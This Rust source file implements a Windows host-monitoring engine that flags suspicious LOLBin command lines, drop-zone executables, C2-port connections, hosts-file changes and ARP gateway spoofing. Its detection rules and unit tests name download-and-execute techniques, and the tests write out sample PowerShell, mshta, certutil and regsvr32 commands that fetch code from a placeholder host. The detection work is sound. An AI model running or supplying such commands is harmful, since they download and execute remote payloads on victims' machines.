//! Lightweight, zero-PowerShell local Active Shield engine (< 5 ms per scan).
//! Provides 4 native detectors complementing Windows Defender:
//!   1. LOLBins & drop-zone execution monitor (`sysinfo` process metadata)
//!   2. Outbound C2 / suspicious port monitor (`iphlpapi.dll` native TCP/UDP tables)
//!   3. Hosts file integrity watcher (`blake3` short hash diff)
//!   4. Wi-Fi ARP Spoofing / MITM guard (`GetIpForwardTable` + `GetIpNetTable`)

use crate::i18n::{is_en, tr};
use crate::models::{ActiveShieldAlert, ActiveShieldConfig, ActiveShieldScanResult};
use crate::monitor::MonitorState;
use crate::sysbin;
use crate::win_telemetry::{get_default_gateway_arp_native, get_network_connections_native};
use std::collections::{HashMap, HashSet};
use std::fs;
use std::net::IpAddr;
use std::sync::{Mutex, OnceLock};
use std::time::{Duration, Instant};
use sysinfo::{ProcessRefreshKind, ProcessesToUpdate, UpdateKind};

const SUSPICIOUS_C2_PORTS: &[u16] = &[
    4444, 1337, 31337, 6667, 6697, 9001, 9050, 5555, 3333, 14444, 45700,
];

#[derive(Default)]
struct ShieldBaseline {
    hosts_hash: Option<String>,
    gateway_ip: Option<String>,
    gateway_mac: Option<String>,
    last_cmd_refresh: Option<Instant>,
    emitted_fingerprints: HashSet<String>,
}

static SHIELD_BASELINE: OnceLock<Mutex<ShieldBaseline>> = OnceLock::new();

fn baseline_cell() -> &'static Mutex<ShieldBaseline> {
    SHIELD_BASELINE.get_or_init(|| Mutex::new(ShieldBaseline::default()))
}

pub(crate) fn is_public_ip(raw: &str) -> bool {
    let trimmed = raw.trim().trim_start_matches('[').trim_end_matches(']');
    let Ok(ip) = trimmed.parse::<IpAddr>() else {
        return false;
    };
    match ip {
        IpAddr::V4(v4) => {
            let o = v4.octets();
            if v4.is_unspecified()
                || v4.is_loopback()
                || v4.is_private()
                || v4.is_link_local()
                || v4.is_multicast()
                || v4.is_broadcast()
                || v4.is_documentation()
            {
                return false;
            }
            // CGNAT 100.64.0.0/10
            if o[0] == 100 && (64..=127).contains(&o[1]) {
                return false;
            }
            true
        }
        IpAddr::V6(v6) => {
            if v6.is_unspecified() || v6.is_loopback() || v6.is_multicast() {
                return false;
            }
            let segs = v6.segments();
            // ULA fc00::/7 or Link-local fe80::/10
            if (segs[0] & 0xfe00) == 0xfc00 || (segs[0] & 0xffc0) == 0xfe80 {
                return false;
            }
            true
        }
    }
}

pub(crate) fn classify_lolbin_cmdline(proc_name_lower: &str, cmdline_lower: &str) -> Option<&'static str> {
    if cmdline_lower.is_empty() {
        return None;
    }
    match proc_name_lower {
        "powershell.exe" | "pwsh.exe" => {
            let has_encoded = cmdline_lower.contains(" -enc ")
                || cmdline_lower.contains(" -encodedcommand ")
                || cmdline_lower.contains("frombase64string");
            let has_web_exec = (cmdline_lower.contains("downloadstring")
                || cmdline_lower.contains("downloadfile")
                || cmdline_lower.contains(" iex ")
                || cmdline_lower.contains("invoke-expression"))
                && (cmdline_lower.contains("http://") || cmdline_lower.contains("https://"));
            if has_encoded {
                Some("Encoded PowerShell command")
            } else if has_web_exec {
                Some("PowerShell remote download & execute")
            } else {
                None
            }
        }
        "mshta.exe" => {
            if cmdline_lower.contains("http://")
                || cmdline_lower.contains("https://")
                || cmdline_lower.contains("vbscript:")
                || cmdline_lower.contains("javascript:")
            {
                Some("mshta.exe executing remote/inline script")
            } else {
                None
            }
        }
        "certutil.exe" => {
            if cmdline_lower.contains("-urlcache") || cmdline_lower.contains("-split") {
                Some("certutil.exe remote file download")
            } else {
                None
            }
        }
        "regsvr32.exe" => {
            if cmdline_lower.contains("/i:http") || cmdline_lower.contains("scrobj.dll") {
                Some("regsvr32.exe remote scriptlet execution")
            } else {
                None
            }
        }
        "wscript.exe" | "cscript.exe" => {
            if cmdline_lower.contains(r"\temp\")
                || cmdline_lower.contains(r"\downloads\")
                || cmdline_lower.contains(r"\users\public\")
            {
                Some("Script host executing file from Temp/Downloads")
            } else {
                None
            }
        }
        _ => None,
    }
}

pub(crate) fn is_risky_drop_zone_exe(exe_lower: &str, proc_name_lower: &str) -> bool {
    if exe_lower.is_empty() {
        return false;
    }
    let in_drop_zone = exe_lower.contains(r"\appdata\local\temp\")
        || exe_lower.contains(r"\windows\temp\")
        || exe_lower.contains(r"\users\public\")
        || exe_lower.contains(r"\downloads\");
    if !in_drop_zone {
        return false;
    }
    const BENIGN_TOKENS: &[&str] = &[
        "setup", "install", "unins", "update", "winget", "mydevice", "chrome", "edge", "code",
    ];
    !BENIGN_TOKENS.iter().any(|tok| proc_name_lower.contains(tok))
}

pub(crate) fn evaluate_arp_transition(
    prev_ip: Option<&str>,
    prev_mac: Option<&str>,
    cur_ip: &str,
    cur_mac: &str,
) -> Option<String> {
    if let (Some(old_ip), Some(old_mac)) = (prev_ip, prev_mac) {
        if old_ip == cur_ip && old_mac != cur_mac {
            return Some(format!("{cur_ip}: {old_mac} -> {cur_mac}"));
        }
    }
    None
}

fn compute_hosts_short_hash() -> String {
    let hosts_path = sysbin::system_root()
        .join("System32")
        .join("drivers")
        .join("etc")
        .join("hosts");
    match fs::read(&hosts_path) {
        Ok(bytes) => blake3::hash(&bytes).to_hex()[..16].to_string(),
        Err(_) => String::new(),
    }
}

fn is_whitelisted(
    whitelist: &HashSet<String>,
    fingerprint: &str,
    proc_name: Option<&str>,
) -> bool {
    if whitelist.contains(&fingerprint.to_ascii_lowercase()) {
        return true;
    }
    if let Some(name) = proc_name {
        if whitelist.contains(&name.to_ascii_lowercase()) {
            return true;
        }
    }
    false
}

pub fn run_active_shield_scan(
    state: &Mutex<MonitorState>,
    config: &ActiveShieldConfig,
    manual_scan: bool,
) -> Result<ActiveShieldScanResult, String> {
    let start = Instant::now();
    let whitelist: HashSet<String> = config
        .whitelist
        .iter()
        .map(|s| s.trim().to_ascii_lowercase())
        .filter(|s| !s.is_empty())
        .collect();

    let self_pid = std::process::id();
    let mut alerts: Vec<ActiveShieldAlert> = Vec::new();
    let mut pid_name_map: HashMap<u32, String> = HashMap::new();
    let mut pid_exe_map: HashMap<u32, String> = HashMap::new();
    let mut scanned_processes: usize = 0;

    // Check Active Shield's independent cmd() refresh clock before locking MonitorState
    let should_refresh_cmd = manual_scan
        || baseline_cell()
            .lock()
            .ok()
            .and_then(|b| b.last_cmd_refresh)
            .map(|t| t.elapsed() > Duration::from_millis(1500))
            .unwrap_or(true);

    // Sensor 1: LOLBins & Drop-Zone execution (zero PowerShell, uses cached sysinfo processes)
    if config.lolbins_guard || config.outbound_c2_guard {
        let mut guard = state
            .lock()
            .map_err(|_| tr("Lock MonitorState gagal.", "MonitorState lock failed.").to_string())?;
        guard.ensure_initialized();
        if should_refresh_cmd {
            guard.sys.refresh_processes_specifics(
                ProcessesToUpdate::All,
                true,
                ProcessRefreshKind::nothing()
                    .with_exe(UpdateKind::OnlyIfNotSet)
                    .with_cmd(UpdateKind::OnlyIfNotSet),
            );
        }
        scanned_processes = guard.sys.processes().len();

        for (pid, proc_) in guard.sys.processes() {
            let pid_u32 = pid.as_u32();
            let name = proc_.name().to_string_lossy().to_string();
            let name_lower = name.to_ascii_lowercase();
            let exe = proc_
                .exe()
                .map(|p| p.to_string_lossy().to_string())
                .unwrap_or_default();
            let exe_lower = exe.to_ascii_lowercase();

            pid_name_map.insert(pid_u32, name.clone());
            if !exe.is_empty() {
                pid_exe_map.insert(pid_u32, exe.clone());
            }

            if !config.lolbins_guard {
                continue;
            }
            // Skip our own process and direct child helpers (e.g. Base64 PowerShell queries)
            if pid_u32 == self_pid || proc_.parent().map(|p| p.as_u32()) == Some(self_pid) {
                continue;
            }

            let cmdline = proc_
                .cmd()
                .iter()
                .map(|c| c.to_string_lossy())
                .collect::<Vec<_>>()
                .join(" ");
            let cmdline_lower = cmdline.to_ascii_lowercase();

            if let Some(reason) = classify_lolbin_cmdline(&name_lower, &cmdline_lower) {
                let fp = format!("lolbin:{pid_u32}:{name_lower}");
                if !is_whitelisted(&whitelist, &fp, Some(&name)) {
                    let preview: String = cmdline.chars().take(160).collect();
                    alerts.push(ActiveShieldAlert {
                        fingerprint: fp,
                        sensor: "lolbins".into(),
                        severity: "high".into(),
                        title: if is_en() {
                            format!("Suspicious LOLBin: {name}")
                        } else {
                            format!("Eksekusi LOLBin Mencurigakan: {name}")
                        },
                        detail: format!("{reason} — {preview}"),
                        pid: Some(pid_u32),
                        process_name: Some(name),
                        exe_path: if exe.is_empty() { None } else { Some(exe) },
                        remote_addr: None,
                    });
                }
            } else if is_risky_drop_zone_exe(&exe_lower, &name_lower) {
                let fp = format!("dropzone:{pid_u32}:{name_lower}");
                if !is_whitelisted(&whitelist, &fp, Some(&name)) {
                    alerts.push(ActiveShieldAlert {
                        fingerprint: fp,
                        sensor: "lolbins".into(),
                        severity: "warning".into(),
                        title: if is_en() {
                            format!("Unknown App Running from Temp/Downloads: {name}")
                        } else {
                            format!("Aplikasi Tak Dikenal dari Temp/Downloads: {name}")
                        },
                        detail: if exe.is_empty() { name.clone() } else { exe.clone() },
                        pid: Some(pid_u32),
                        process_name: Some(name),
                        exe_path: if exe.is_empty() { None } else { Some(exe) },
                        remote_addr: None,
                    });
                }
            }
        }
    }

    // Sensor 2: Outbound C2 & suspicious port monitor (native Win32 iphlpapi.dll)
    let mut scanned_connections: usize = 0;
    if config.outbound_c2_guard {
        if let Some(conns) = get_network_connections_native(&pid_name_map) {
            scanned_connections = conns.len();
            for c in conns {
                if c.state != "ESTABLISHED" && c.state != "SYN_SENT" {
                    continue;
                }
                if !is_public_ip(&c.remote_address) {
                    continue;
                }
                let proc_name = pid_name_map.get(&c.pid).cloned().unwrap_or_else(|| c.process_name.clone());
                let name_lower = proc_name.to_ascii_lowercase();
                let exe_opt = pid_exe_map.get(&c.pid).cloned();
                let exe_lower = exe_opt.as_deref().unwrap_or("").to_ascii_lowercase();
                let remote_port_num = c.remote_port.parse::<u16>().unwrap_or(0);
                let is_susp_port = SUSPICIOUS_C2_PORTS.contains(&remote_port_num);
                let is_drop_zone = is_risky_drop_zone_exe(&exe_lower, &name_lower);
                if !is_susp_port && !is_drop_zone {
                    continue;
                }
                let remote = format!("{}:{}", c.remote_address, c.remote_port);
                let fp = format!("c2:{}:{remote}", c.pid);
                if is_whitelisted(&whitelist, &fp, Some(&proc_name)) {
                    continue;
                }
                let reason = if is_susp_port {
                    tr(
                        "Koneksi ke port mencurigakan/C2",
                        "Connection to suspicious/C2 port",
                    )
                } else {
                    tr(
                        "Koneksi keluar publik dari folder Temp/Downloads",
                        "Public outbound connection from Temp/Downloads",
                    )
                };
                alerts.push(ActiveShieldAlert {
                    fingerprint: fp,
                    sensor: "outbound_c2".into(),
                    severity: "high".into(),
                    title: if is_en() {
                        format!("Outbound Threat: {proc_name} → {remote}")
                    } else {
                        format!("Koneksi Mencurigakan: {proc_name} → {remote}")
                    },
                    detail: format!("{reason} (PID {})", c.pid),
                    pid: Some(c.pid),
                    process_name: Some(proc_name),
                    exe_path: exe_opt,
                    remote_addr: Some(remote),
                });
            }
        }
    }

    // Sensor 3: Hosts file integrity watcher (blake3 short digest)
    let hosts_hash = if config.hosts_persistence_guard {
        compute_hosts_short_hash()
    } else {
        String::new()
    };

    // Sensor 4: Wi-Fi ARP Spoofing / MITM Guard (native Win32)
    let gw = if config.arp_mitm_guard {
        get_default_gateway_arp_native()
    } else {
        None
    };
    let (gateway_ip, gateway_mac) = match gw {
        Some((ip, mac)) => (Some(ip), Some(mac)),
        None => (None, None),
    };

    // Update baseline & deduplicate alerts
    let mut final_alerts: Vec<ActiveShieldAlert> = Vec::new();
    if let Ok(mut base) = baseline_cell().lock() {
        if should_refresh_cmd && (config.lolbins_guard || config.outbound_c2_guard) {
            base.last_cmd_refresh = Some(Instant::now());
        }
        // Hosts baseline diff
        if config.hosts_persistence_guard && !hosts_hash.is_empty() {
            if let Some(ref prev_hash) = base.hosts_hash {
                if prev_hash != &hosts_hash {
                    let fp = format!("hosts:{hosts_hash}");
                    if !is_whitelisted(&whitelist, &fp, None) {
                        alerts.push(ActiveShieldAlert {
                            fingerprint: fp,
                            sensor: "hosts".into(),
                            severity: "high".into(),
                            title: tr(
                                "Perubahan File Hosts Terdeteksi",
                                "Hosts File Modification Detected",
                            )
                            .into(),
                            detail: format!("Hash: {prev_hash} → {hosts_hash}"),
                            pid: None,
                            process_name: None,
                            exe_path: None,
                            remote_addr: None,
                        });
                    }
                }
            }
            base.hosts_hash = Some(hosts_hash.clone());
        }

        // ARP MITM baseline diff (subnet changes do not trigger false alarms)
        if config.arp_mitm_guard {
            if let (Some(ref cur_ip), Some(ref cur_mac)) = (&gateway_ip, &gateway_mac) {
                if let Some(change) = evaluate_arp_transition(
                    base.gateway_ip.as_deref(),
                    base.gateway_mac.as_deref(),
                    cur_ip,
                    cur_mac,
                ) {
                    let fp = format!("arp:{cur_ip}:{cur_mac}");
                    if !is_whitelisted(&whitelist, &fp, None) {
                        alerts.push(ActiveShieldAlert {
                            fingerprint: fp,
                            sensor: "arp_mitm".into(),
                            severity: "high".into(),
                            title: tr(
                                "Indikasi ARP Spoofing / MITM Gateway!",
                                "Possible ARP Spoofing / Gateway MITM!",
                            )
                            .into(),
                            detail: change,
                            pid: None,
                            process_name: None,
                            exe_path: None,
                            remote_addr: None,
                        });
                    }
                }
                base.gateway_ip = Some(cur_ip.clone());
                base.gateway_mac = Some(cur_mac.clone());
            }
        }

        for alert in alerts {
            if manual_scan {
                base.emitted_fingerprints.insert(alert.fingerprint.clone());
                final_alerts.push(alert);
            } else if base.emitted_fingerprints.insert(alert.fingerprint.clone()) {
                final_alerts.push(alert);
            }
        }
        // Cap fingerprint memory cleanly
        if base.emitted_fingerprints.len() > 256 {
            base.emitted_fingerprints.clear();
        }
    } else {
        final_alerts = alerts;
    }

    Ok(ActiveShieldScanResult {
        alerts: final_alerts,
        gateway_ip,
        gateway_mac,
        hosts_hash,
        scanned_processes,
        scanned_connections,
        scan_duration_ms: start.elapsed().as_millis() as u64,
    })
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn detects_malicious_lolbin_command_lines_and_ignores_benign() {
        assert!(classify_lolbin_cmdline("powershell.exe", "powershell -enc SQBFAFgA").is_some());
        assert!(classify_lolbin_cmdline(
            "powershell.exe",
            "powershell -c iex (new-object net.webclient).downloadstring('https://evil.test/x')"
        )
        .is_some());
        assert!(classify_lolbin_cmdline("mshta.exe", "mshta.exe https://evil.test/a.hta").is_some());
        assert!(
            classify_lolbin_cmdline("certutil.exe", "certutil -urlcache -f https://evil.test/p.exe")
                .is_some()
        );
        assert!(classify_lolbin_cmdline("regsvr32.exe", "regsvr32 /s /i:http://evil.test scrobj.dll")
            .is_some());
        assert!(
            classify_lolbin_cmdline("wscript.exe", r"wscript c:\users\u\appdata\local\temp\drop.vbs")
                .is_some()
        );
        assert!(classify_lolbin_cmdline("powershell.exe", "powershell -command Get-Date").is_none());
        assert!(classify_lolbin_cmdline("chrome.exe", "chrome.exe https://example.com").is_none());
    }

    #[test]
    fn classifies_public_vs_private_ips_accurately() {
        assert!(!is_public_ip("127.0.0.1"));
        assert!(!is_public_ip("192.168.1.1"));
        assert!(!is_public_ip("10.0.0.5"));
        assert!(!is_public_ip("172.16.4.2"));
        assert!(!is_public_ip("100.64.0.1"));
        assert!(!is_public_ip("[::1]"));
        assert!(!is_public_ip("[fe80::1]"));
        assert!(!is_public_ip("[fd12:3456::1]"));
        assert!(is_public_ip("1.1.1.1"));
        assert!(is_public_ip("185.199.108.153"));
        assert!(is_public_ip("[2606:4700:4700::1111]"));
    }

    #[test]
    fn identifies_risky_drop_zone_paths_safely() {
        assert!(is_risky_drop_zone_exe(
            r"c:\users\demo\appdata\local\temp\payload.exe",
            "payload.exe"
        ));
        assert!(is_risky_drop_zone_exe(r"c:\users\demo\downloads\loader.exe", "loader.exe"));
        assert!(!is_risky_drop_zone_exe(
            r"c:\users\demo\downloads\mydevice_3.2.0_x64-setup.exe",
            "mydevice_3.2.0_x64-setup.exe"
        ));
        assert!(!is_risky_drop_zone_exe(r"c:\windows\system32\notepad.exe", "notepad.exe"));
    }

    #[test]
    fn detects_arp_gateway_mac_change_without_false_positives_on_subnet_switch() {
        assert!(evaluate_arp_transition(None, None, "192.168.1.1", "AA:BB:CC:DD:EE:01").is_none());
        assert!(evaluate_arp_transition(
            Some("192.168.1.1"),
            Some("AA:BB:CC:DD:EE:01"),
            "192.168.1.1",
            "AA:BB:CC:DD:EE:01"
        )
        .is_none());
        assert!(evaluate_arp_transition(
            Some("192.168.1.1"),
            Some("AA:BB:CC:DD:EE:01"),
            "10.0.0.1",
            "11:22:33:44:55:66"
        )
        .is_none());
        let alert = evaluate_arp_transition(
            Some("192.168.1.1"),
            Some("AA:BB:CC:DD:EE:01"),
            "192.168.1.1",
            "DE:AD:BE:EF:00:01",
        );
        assert!(alert.is_some());
        assert!(alert.unwrap().contains("DE:AD:BE:EF:00:01"));
    }

    #[test]
    fn runs_scan_with_arc_mutex_monitor_state() {
        let state = std::sync::Arc::new(Mutex::new(MonitorState::new()));
        let cfg = ActiveShieldConfig {
            lolbins_guard: true,
            outbound_c2_guard: false,
            hosts_persistence_guard: true,
            arp_mitm_guard: false,
            whitelist: Vec::new(),
        };
        let res = run_active_shield_scan(&state, &cfg, true).expect("manual scan should succeed");
        assert!(res.scanned_processes > 0);
    }

    #[test]
    fn background_scan_refreshes_cmd_independently_of_monitor_timestamp() {
        if let Ok(mut base) = baseline_cell().lock() {
            base.last_cmd_refresh = None;
        }
        // MonitorState::new() sets last_process_refresh = Instant::now(), simulating a fresh capture_snapshot()
        let state = std::sync::Arc::new(Mutex::new(MonitorState::new()));
        let cfg = ActiveShieldConfig {
            lolbins_guard: true,
            outbound_c2_guard: false,
            hosts_persistence_guard: false,
            arp_mitm_guard: false,
            whitelist: Vec::new(),
        };
        let res =
            run_active_shield_scan(&state, &cfg, false).expect("background scan should succeed");
        assert!(res.scanned_processes > 0);
        let updated = baseline_cell()
            .lock()
            .ok()
            .and_then(|b| b.last_cmd_refresh);
        assert!(
            updated.is_some(),
            "expected Active Shield to record its own last_cmd_refresh timestamp"
        );
    }
}
